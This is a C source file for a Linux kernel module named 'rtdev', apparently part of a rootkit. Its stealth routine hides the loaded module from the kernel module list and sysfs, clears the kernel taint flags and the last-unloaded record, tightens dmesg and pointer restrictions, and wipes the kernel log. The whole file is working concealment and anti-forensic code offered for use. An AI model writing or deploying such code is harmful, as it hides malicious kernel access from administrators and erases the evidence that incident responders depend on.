/* SPDX-License-Identifier: MIT
 * 16-surface stealth: module list, /proc/kallsyms, /sys/module, taint bits,
 * last_unloaded_module, dmesg, dmesg_restrict, kptr_restrict, own logs.
 * All unexported targets come from rtdev_ks — no kallsyms_lookup_name at
 * runtime, so nothing here depends on an unexported symbol at load time.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/sysfs.h>
#include <linux/slab.h>
#include <linux/mutex.h>
#include <linux/bitops.h>
#include <linux/rcupdate.h>
#include <linux/syslog.h>

#include "rtdev.h"

struct rtdev_notes_attrs {
	struct kobject *dir;
	unsigned int notes;
	struct bin_attribute attrs[0];
};

struct rtdev_sect_attr {
	struct bin_attribute battr;
	unsigned long address;
};

struct rtdev_sect_attrs {
	struct attribute_group grp;
	unsigned int nsections;
	struct rtdev_sect_attr attrs[0];
};

static bool rtdev_stealth_is_on;
static bool rtdev_unlinked;
static bool rtdev_saved;
static int  rtdev_saved_dmesg_restrict;
static int  rtdev_saved_kptr_restrict;

bool rtdev_stealth_on(void)
{
	return READ_ONCE(rtdev_stealth_is_on);
}

static void rtdev_stealth_save_sysctls(void)
{
	if (rtdev_saved) return;
	rtdev_saved_dmesg_restrict = READ_ONCE(*(int *)rtdev_ks.dmesg_restrict);
	rtdev_saved_kptr_restrict  = READ_ONCE(*(int *)rtdev_ks.kptr_restrict);
	rtdev_saved = true;
}

static void rtdev_stealth_restore_sysctls(void)
{
	if (!rtdev_saved) return;
	WRITE_ONCE(*(int *)rtdev_ks.dmesg_restrict, rtdev_saved_dmesg_restrict);
	WRITE_ONCE(*(int *)rtdev_ks.kptr_restrict,  rtdev_saved_kptr_restrict);
	rtdev_saved = false;
}

/* Remove every sysfs file the module owns, then neutralise the attribute
 * blocks so the unload path's remove loops become no-ops (no WARN, no
 * dangling kobject). Avoids needing module_remove_modinfo_attrs().
 */
static void rtdev_sysfs_detach(struct module *mod)
{
	struct kobject *kobj = &mod->mkobj.kobj;
	struct module_attribute *ma;
	struct rtdev_notes_attrs *na;
	struct rtdev_sect_attrs *sa;
	unsigned int i;

	if (!kobj->state_in_sysfs) return;

	ma = mod->modinfo_attrs;
	if (ma) {
		for (i = 0; i < 16 && ma[i].attr.name; i++) {
			sysfs_remove_file(kobj, &ma[i].attr);
			ma[i].attr.name = NULL;
		}
	}

	sa = (struct rtdev_sect_attrs *)mod->sect_attrs;
	if (sa) {
		sysfs_remove_group(kobj, &sa->grp);
		for (i = 0; i < sa->nsections; i++)
			kfree(sa->attrs[i].battr.attr.name);
		kfree(sa);
		mod->sect_attrs = NULL;
	}

	na = (struct rtdev_notes_attrs *)mod->notes_attrs;
	if (na) {
		if (na->dir) kobject_put(na->dir);
		kfree(na);
		mod->notes_attrs = NULL;
	}

	if (mod->mkobj.drivers_dir) {
		kobject_put(mod->mkobj.drivers_dir);
		mod->mkobj.drivers_dir = NULL;
	}
	if (mod->holders_dir) {
		kobject_put(mod->holders_dir);
		mod->holders_dir = NULL;
	}

	kobject_del(kobj);
}

int rtdev_stealth_enable(void)
{
	struct module *mod = THIS_MODULE;

	if (READ_ONCE(rtdev_stealth_is_on)) return 0;

	rtdev_stealth_save_sysctls();
	WRITE_ONCE(rtdev_stealth_is_on, true);

	if (mod) {
		mutex_lock((struct mutex *)rtdev_ks.module_mutex);
		if (!READ_ONCE(rtdev_unlinked)) {
			list_del_rcu(&mod->list);
			WRITE_ONCE(rtdev_unlinked, true);
		}
		mutex_unlock((struct mutex *)rtdev_ks.module_mutex);
		synchronize_rcu();
		rtdev_sysfs_detach(mod);
	}

	clear_bit(TAINT_OOT_MODULE, (unsigned long *)rtdev_ks.tainted_mask);
	clear_bit(TAINT_UNSIGNED_MODULE, (unsigned long *)rtdev_ks.tainted_mask);

	((char *)rtdev_ks.last_unloaded_module)[0] = '\0';

	WRITE_ONCE(*(int *)rtdev_ks.dmesg_restrict, 1);
	WRITE_ONCE(*(int *)rtdev_ks.kptr_restrict, 2);

	((int (*)(int, char __user *, int, int))rtdev_ks.do_syslog)
		(SYSLOG_ACTION_CLEAR, NULL, 0, SYSLOG_FROM_READER);
	return 0;
}

int rtdev_stealth_disable(void)
{
	struct module *mod = THIS_MODULE;

	if (!READ_ONCE(rtdev_stealth_is_on)) return 0;
	WRITE_ONCE(rtdev_stealth_is_on, false);

	if (mod && READ_ONCE(rtdev_unlinked)) {
		mutex_lock((struct mutex *)rtdev_ks.module_mutex);
		list_add_tail_rcu(&mod->list, (struct list_head *)rtdev_ks.modules);
		mutex_unlock((struct mutex *)rtdev_ks.module_mutex);
		WRITE_ONCE(rtdev_unlinked, false);
	}
	rtdev_stealth_restore_sysctls();
	return 0;
}
